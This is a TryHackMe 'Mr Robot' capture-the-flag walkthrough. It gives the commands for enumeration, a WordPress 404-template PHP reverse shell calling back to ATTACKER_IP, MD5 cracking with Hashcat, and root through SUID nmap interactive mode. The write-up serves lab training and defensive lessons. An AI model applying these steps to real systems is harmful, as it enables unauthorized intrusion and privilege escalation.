# TryHackMe - Mr Robot

* **Platform:** TryHackMe
* **Room:** Mr Robot
* **Difficulty:** Medium
* **Tools Used:** RustScan, FFUF, curl, base64, hashid, Hashcat, netcat, GTFOBins (nmap)


## TL;DR Summary
```txt
       Port Enumeration
              ↓
  Web Directory Enumeration
              ↓
         robots.txt
              ↓
     Key 1 + fsocity.dic
              ↓
          /license
              ↓
      Base64 Credentials
              ↓
       WordPress Login
              ↓
         404 Template
              ↓
      PHP Reverse Shell
              ↓
          robot User
              ↓
           MD5 Hash
              ↓
           Hashcat
              ↓
            Key 2
              ↓
          SUID Nmap
              ↓
             Root
              ↓
            Key 3
```

## Enumeration

Set the target IP:

```bash
export ip=10.49.133.120
```

Run RustScan with service detection:

```bash
rustscan -a $ip -- -sV
22/tcp   open  ssh
80/tcp   open  http
443/tcp  open  https
```
There are three open ports.

Next, enumerate the web server using FFUF:

```bash
ffuf -u http://$ip/FUZZ -w /usr/share/wordlists/dirb/common.txt
license
robots.txt
wp-admin
wp-login
```
We got many results.

Check `robots.txt`:

```bash
curl http://$ip/robots.txt
fsocity.dic
key-1-of-3.txt
```

Download the wordlist:

```bash
wget http://$ip/fsocity.dic
```

Retrieve the first key:

```bash
curl http://$ip/key-1-of-3.txt
```

**Key 1:** `********************************`

> Note: this key needed no authentication at all — just knowledge of the path from `robots.txt`. A good reminder that `robots.txt` is a suggestion for crawlers, not an access control.

## Analysis

The enumeration shows that the target is running Apache on ports `80` and `443`.

The web directory enumeration reveals a WordPress installation through:

```text
/wp-admin
/wp-login
```

The `robots.txt` file exposes two interesting files:

```text
fsocity.dic
key-1-of-3.txt
```

The first key can be accessed directly.

The `/license` page also contains an encoded string. Decode it using Base64:

```bash
echo 'ZWxsaW90OkVSMjgtMDY1Mgo=' | base64 -d
******:*********
```

Base64 is encoding, not encryption — it's trivially reversible, so it should never be used to "protect" credentials.

These credentials can be used to access the WordPress login page.

## Exploitation

Go to:

```text
http://$ip/wp-login
```

Log in using the discovered credentials.

After logging in, navigate to:

```text
Appearance → Editor → 404 Template
```

WordPress renders theme files (including the 404 template) as PHP when requested. An authenticated user with template-edit access can overwrite this file with arbitrary PHP — that's what turns this into remote code execution.

Prepare a PHP reverse shell:

```bash
nano /usr/share/webshells/php/php-reverse-shell.php
```

Change the IP and port:

```php
$ip = 'ATTACKER_IP';
$port = 4444;
```

Copy the PHP reverse-shell code and replace the contents of the 404 template.

Start a listener:

```bash
nc -lnvp 4444
```

Trigger the modified template by requesting a random URL:

```text
http://$ip/random_value
```

A reverse shell is received.

Upgrade the shell:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```
```bash
daemon@ip-10-49-133-120:/home$ ls
robot  ubuntu
daemon@ip-10-49-133-120:/home$ cd robot
daemon@ip-10-49-133-120:/home/robot$ ls -la
-r-------- 1 robot robot   33 Nov 13  2015 key-2-of-3.txt
-rw-r--r-- 1 robot robot   39 Nov 13  2015 password.raw-md5
```
Two users exist in `/home`. In `robot`'s home directory I found two files — `key-2-of-3.txt` is unreadable by us, but `password.raw-md5` is.

Read the MD5 hash:

```bash
cat password.raw-md5
robot:c3fcd3d76192e4007dfb496cca67e13b
```

Identify the hash with `hashid`:

```bash
hashid -m 'c3fcd3d76192e4007dfb496cca67e13b'
[+] MD2
[+] MD5 [Hashcat Mode: 0]
[+] MD4 [Hashcat Mode: 900]
[+] Double MD5
```

MD5 is the most likely match given the length and common usage.

Crack it with Hashcat:

```bash
hashcat -m 0 'c3fcd3d76192e4007dfb496cca67e13b' /usr/share/wordlists/rockyou.txt
c3fcd3d76192e4007dfb496cca67e13b:**************************
```

Switch to the `robot` user:

```bash
su robot
cat key-2-of-3.txt
```
Read the second key.

**Key 2:** `********************************`

## Privilege Escalation

Check for SUID binaries:

```bash
find / -perm -u=s 2>/dev/null
/usr/local/bin/nmap
```
An interesting SUID binary is found — nmap running with SUID root is a known privesc vector on older versions that ship an interactive mode.

We got a one-liner exploit from [GTFOBins](https://gtfobins.github.io/gtfobins/nmap/#shell) for nmap SUID.

Run:

```bash
nmap --interactive
Welcome to Interactive Mode -- press h <enter> for help
nmap> !/bin/sh
sh: 1: !/bin/sh: not found
nmap> bash
root@ip-10-49-133-120:~# cd /root
root@ip-10-49-133-120:/root# ls
firstboot_done  key-3-of-3.txt
root@ip-10-49-133-120:/root# cat key-3-of-3.txt
```
On this target, the GTFOBins `!/bin/sh` method did not work. Trying `bash` instead worked and gave a root shell — a reminder that GTFOBins commands can behave differently depending on the installed version and environment, so it's worth verifying alternatives when the documented one fails.

**Key 3:** `********************************`


## What We Learned

* **Enumeration:** Nmap/RustScan and FFUF can quickly identify open services and interesting web directories.
* **Information Disclosure:** `robots.txt` can expose sensitive files that should not be publicly accessible.
* **Encoding:** Base64 is encoding, not encryption, and encoded data can easily be recovered.
* **Web Exploitation:** An authenticated WordPress user with access to edit PHP templates can potentially achieve code execution.
* **Password Cracking:** MD5 hashes can be cracked offline using tools such as Hashcat and wordlists like `rockyou.txt`.
* **Privilege Escalation:** SUID binaries should always be checked because they may allow commands to execute with elevated privileges.
* **Nmap:** Older Nmap versions with interactive functionality can be abused when the binary has SUID permissions.
* **Method Verification:** A technique found in a reference such as GTFOBins may behave differently depending on the installed version and environment, so commands should be verified on the target.